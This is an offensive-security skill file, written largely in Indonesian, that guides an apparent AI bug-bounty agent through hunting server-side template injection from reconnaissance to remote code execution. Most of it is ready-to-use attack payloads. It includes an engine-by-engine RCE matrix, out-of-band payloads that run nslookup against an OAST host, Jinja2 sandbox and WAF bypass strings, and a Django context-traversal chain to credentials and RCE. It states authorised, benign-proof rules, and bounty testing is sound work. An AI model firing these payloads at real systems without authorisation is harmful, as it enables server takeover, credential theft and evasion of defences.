---
name: hunt-ssti
description: Server-Side Template Injection (SSTI) hunting from recon to RCE — high-value sinks (email/notification builders, PDF/invoice/report exporters, legacy SSR/CMS, webhook formatters, AI prompt wrappers), universal polyglot fingerprinting, blind/OOB detection, engine-specific RCE matrix, and Jinja2 sandbox/WAF bypass. Use when user input may reach a template engine, when the UI hints "use {{first_name}}", or when testing PDF/email/webhook/report features.
---

# HUNT-SSTI — Server-Side Template Injection: Recon → RCE

> **Fase:** Phase 2 (petakan sink) → Phase 3 (sweep + fingerprint + blind) →
> Phase 4 (eksploitasi + validasi). Jangan semprot `{{7*7}}` ke search bar;
> SSTI bernilai tinggi justru di fitur yang **merender template di server**.
>
> **Pasangan:** `web2-vuln-classes` §14 (ringkasan), `security-arsenal`
> (payload), `hunt-nodejs` Phase 5 (EJS/Pug), `hunt-springboot` (SpEL/
> Thymeleaf), `hunt-laravel` (Blade), `hunt-nextjs` (RSC/SSR),
> `source-audit` (sink template di kode), `argus` (OOB).

## 0. Prinsip

- **SSTI ≠ CSTI.** `{{7*7}}` yang dievaluasi Angular/Vue di browser adalah
  client-side template injection (CSTI), bukan SSTI. Cek `view-source`,
  disable JS, atau bandingkan response mentah vs DOM.
- **Benign proof only.** `7*7`, `id`, `whoami`, `hostname`. Baca
  `/etc/passwd` hanya bila perlu; jangan pernah menjalankan command destruktif
  atau reverse shell ke pihak ketiga.
- **Async worker = response 202 bukan bukti.** Email queue, PDF worker,
  webhook delivery, dan notification builder sering mengembalikan
  `202 Accepted {"ok":true}`. Gunakan OOB/time/error oracle, bukan body response.
- **Satu request per hipotesis.** Time-based payload `range(10000000)` dibatasi;
  jangan loop besar.

## 1. High-value sinks (Phase 2 — recon)

| Fitur | Field yang sering masuk template |
|---|---|
| Custom email & notification builder | invite subject, signature, campaign body, password-reset/team-invite template |
| PDF / invoice / report exporter | billing address, company name, receipt note, filename, metadata |
| Legacy SSR & CMS page builder | custom themes, bio pages, 404/error routes, i18n strings |
| Webhook & workflow formatter | Slack/Jira payload template, CSV header, alert body |
| AI prompt / agent wrapper | custom system instructions yang memakai Jinja2/Liquid/Handlebars |
| Admin-configurable template | email subject, notification rule, PDF header/footer, SMS template |

**Recon signal (langsung jadi target):**

- UI/docs menulis `Use {{first_name}} to personalize`, `{{company}}`,
  `{% if ... %}`, `Liquid`, `Handlebars`, `Twig`, `Jinja`, `Freemarker`.
- Error page menyebut nama template/engine, atau stack trace `jinja2.exceptions`,
  `Twig\Error`, `freemarker.core`, `EJS`.
- Fitur “preview email/PDF”, “test webhook”, “render template”, “custom theme”.
- Response 200 yang mengembalikan HTML/PDF hasil generate dari input kita.
- `X-Powered-By`, cookie framework, atau source map yang mengarah ke engine.

## 2. Universal probe & fingerprint tree (Phase 3)

**Polyglot deteksi (kirim sebagai satu nilai):**

```
${{<%[%'"}}%\
```

Lalu petakan hasil evaluasi:

| Payload | Hasil | Engine |
|---|---|---|
| `${7*7}` | `49` | FreeMarker, Velocity, Thymeleaf, Smarty, Mako |
| `{{7*7}}` | `49` | Jinja2 **atau** Twig (ambigu — lanjut bedakan) |
| `{{7*'7'}}` | `7777777` | **Jinja2** (Python string multiplication) |
| `{{7*'7'}}` | `49` | **Twig** (PHP numeric coercion) |
| `<%= 7*7 %>` | `49` | ERB (Ruby) / EJS (Node) |
| `#{7*7}` | `49` | Mako / Ruby Slim / Pug |
| `*{7*7}` | `49` | Spring Thymeleaf |
| `${7*7}` + SpEL error | `49` | Spring EL / Thymeleaf |

**False positive check:** jika `{{7*7}}` berubah jadi `49` hanya di DOM dan
response mentah masih `{{7*7}}` → CSTI (Angular/Vue), bukan SSTI.

## 3. Blind SSTI — OOB & side-channel (Phase 3)

Response body bukan satu-satunya oracle. Urutan yang dipakai:

1. **Escape sequence** — keluar dari konteks template:
   ```
   }}}{{7*7}}{{
   ```
2. **Time-based (sync endpoint):**
   - Jinja2: `{{range(10000000)|list}}`
   - Velocity: `#set($x=1..9999999)`
   - Ukur TTFB, bukan total; bandingkan dengan baseline.
3. **DNS/HTTP OOB (async worker / email / PDF):**
   - Jinja2: `{{''.__class__.__mro__[1].__subclasses__()[X]('nslookup UNIQUE.oast.pro',shell=True)}}`
     (cari index `X` yang valid dulu; jangan hardcode).
   - FreeMarker: `${"freemarker.template.utility.Execute"?new()("nslookup UNIQUE.oast.pro")}`
   - Twig: `{{['nslookup UNIQUE.oast.pro']|filter('system')}}`
4. **Error oracle:**
   - `{{1/0}}` → 500 `ZeroDivisionError` (Jinja2)
   - `{{1/0}}` / `{{7/0}}` di engine lain → error khas engine.
5. **Side channel:** cek inbox sendiri pada password-reset & team-invite
   template; cek metadata PDF yang dihasilkan; cek webhook yang terkirim.

## 4. RCE payload matrix (Phase 3–4)

| Engine | Payload benign |
|---|---|
| Jinja2 (Python) | `{{cycler.__init__.__globals__.os.popen('id').read()}}` |
| Jinja2 (alt) | `{{config.__class__.__init__.__globals__['os'].popen('id').read()}}` |
| Twig (PHP) | `{{['id']|filter('system')}}` |
| Twig (alt) | `{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}` |
| FreeMarker (Java) | `<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}` |
| EJS / Pug (Node) | `<%= process.mainModule.require('child_process').execSync('id') %>` |
| ERB (Ruby) | `<%= `id` %>` atau `<%= IO.popen('id').readlines() %>` |
| Smarty (PHP) | `{system('id')}` (jika `{php}`/modifier tidak dimatikan) |
| Velocity (Java) | `#set($x='')#set($rt=$x.class.forName('java.lang.Runtime'))...` |
| SpEL / Thymeleaf | `*{T(java.lang.Runtime).getRuntime().exec('id')}` (SpEL) |
| Handlebars | gadget prototype pollution → lihat `hunt-nodejs` |
| Django (Python) | `{{6|add:7}}` → `13`; `{% if 1 %}YES{% endif %}` → `YES` |

**Aturan proof:** command `id`/`whoami`/`hostname`; output harus muncul di
response, PDF, email, atau OOB. Simpan request + response + timestamp.

## 4b. Django — context traversal → RCE

Django tidak mendukung `*`; pembeda utamanya `|add` dan `{% %}`. Yang
berbahaya adalah **objek context**, bukan sintaksnya. Rantai nyata
(Google Formbox, $75k):

1. Input user di-compile sebagai template — error page, atau custom tag
   `{% load csp_render %}{% render_csp form.data.payload %}` yang me-render
   parameter mentah dengan context penuh.
2. `Path` object di context → `.parents`, `.iterdir`, `.read_text` (file read).
3. `form_meta.all` → record form lain tanpa access check (IDOR via template).
4. `.iterdir` → generator → `.gi_frame.f_globals.sys.modules` → semua modul.
5. `sys.modules` → client DB → transaksi begin/rollback → refresh credential.
6. `gc.get_objects()` → token; source `eval(form_definition)` → RCE.

Django hanya memblokir nama berawalan `_` dan method `alters_data`;
`gi_frame` dan `f_globals` legal. HTML escaping tidak menutup jalur ini.
Detail lengkap + kontrol: `hunt-python-web` §3.

---

## 5. Sandbox / WAF bypass (Phase 4)

Contoh Jinja2 yang memblokir `__init__`, `os`, `popen`:

```jinja
{{cycler|attr('\x5f\x5finit\x5f\x5f')|attr('\x5f\x5fglobals\x5f\x5f')['os']['popen']('id')|attr('read')()}}
```

Atau pindahkan string terlarang ke query param:

```
?c=__init__
{{cycler|attr(request.args.c)}}
```

Teknik lain:

- `|attr('...')` untuk akses atribut tanpa titik.
- Hex/Unicode escape: `\x5f\x5f`, `\u005f\u005f`.
- String concat: `'__' ~ 'class' ~ '__'` (Twig), `['__class__']` vs `.`.
- `lipsum.__globals__`, `cycler`, `joiner`, `namespace`, `request`.
- Twig: `attribute()`, `filter`, `map`, `reduce`, `_self.env`.
- FreeMarker: `?new()`, `?api`, `ObjectConstructor`, `Execute`.
- General: case/comment/newline, double URL-encode, JSON unicode, chunked,
  parameter pollution, ganti Content-Type.

## 6. Impact & chaining

- **RCE** = Critical (server-side command execution).
- **Blind template eval + data read** = High (mis. email/PDF berisi data
  internal, atau template bisa membaca object/config).
- **CSTI** = XSS class (bukan SSTI); nilai terpisah.
- Chain yang sering dibayar:
  - SSTI di email template → baca object internal / token.
  - SSTI di PDF exporter → file read → secret → ATO.
  - SSTI di admin panel → RCE.
  - SSTI di AI prompt wrapper → prompt/template escape → data exfil.
  - SSTI Django → context traversal → file/record lain → credential → RCE.

## 7. Checklist per endpoint

- [ ] Identifikasi engine dari docs/error/header/source.
- [ ] Kirim polyglot + `{{7*7}}`, `${7*7}`, `<%= 7*7 %>`, `#{7*7}`, `*{7*7}`.
- [ ] Cek false positive CSTI (response mentah vs DOM, disable JS).
- [ ] Jika async: OOB DNS/HTTP + time-based + error oracle.
- [ ] Eskalasi ke RCE dengan command benign.
- [ ] Jika diblokir: `|attr` + hex/unicode + request arg pivot.
- [ ] Django: `{{6|add:7}}` + map objek context (Path/record/generator) → `hunt-python-web` §3.
- [ ] Catat di `PROBES.md` (status HIT/DEAD/N-A) dan `INJECTION-MAP.md`.
- [ ] Simpan bukti: request, response/PDF/email, timestamp, engine.

## 8. Sumber

- Mehul Panchal (@CyberMehul), “Bug Bounty SSTI from Recon to RCE”, X,
  2026-11-20 — <https://x.com/CyberMehul/status/2123749699052327394>
- Ringkasan lengkap + gambar: `../bughunt-core/resources/field-tips-2026-11.md`
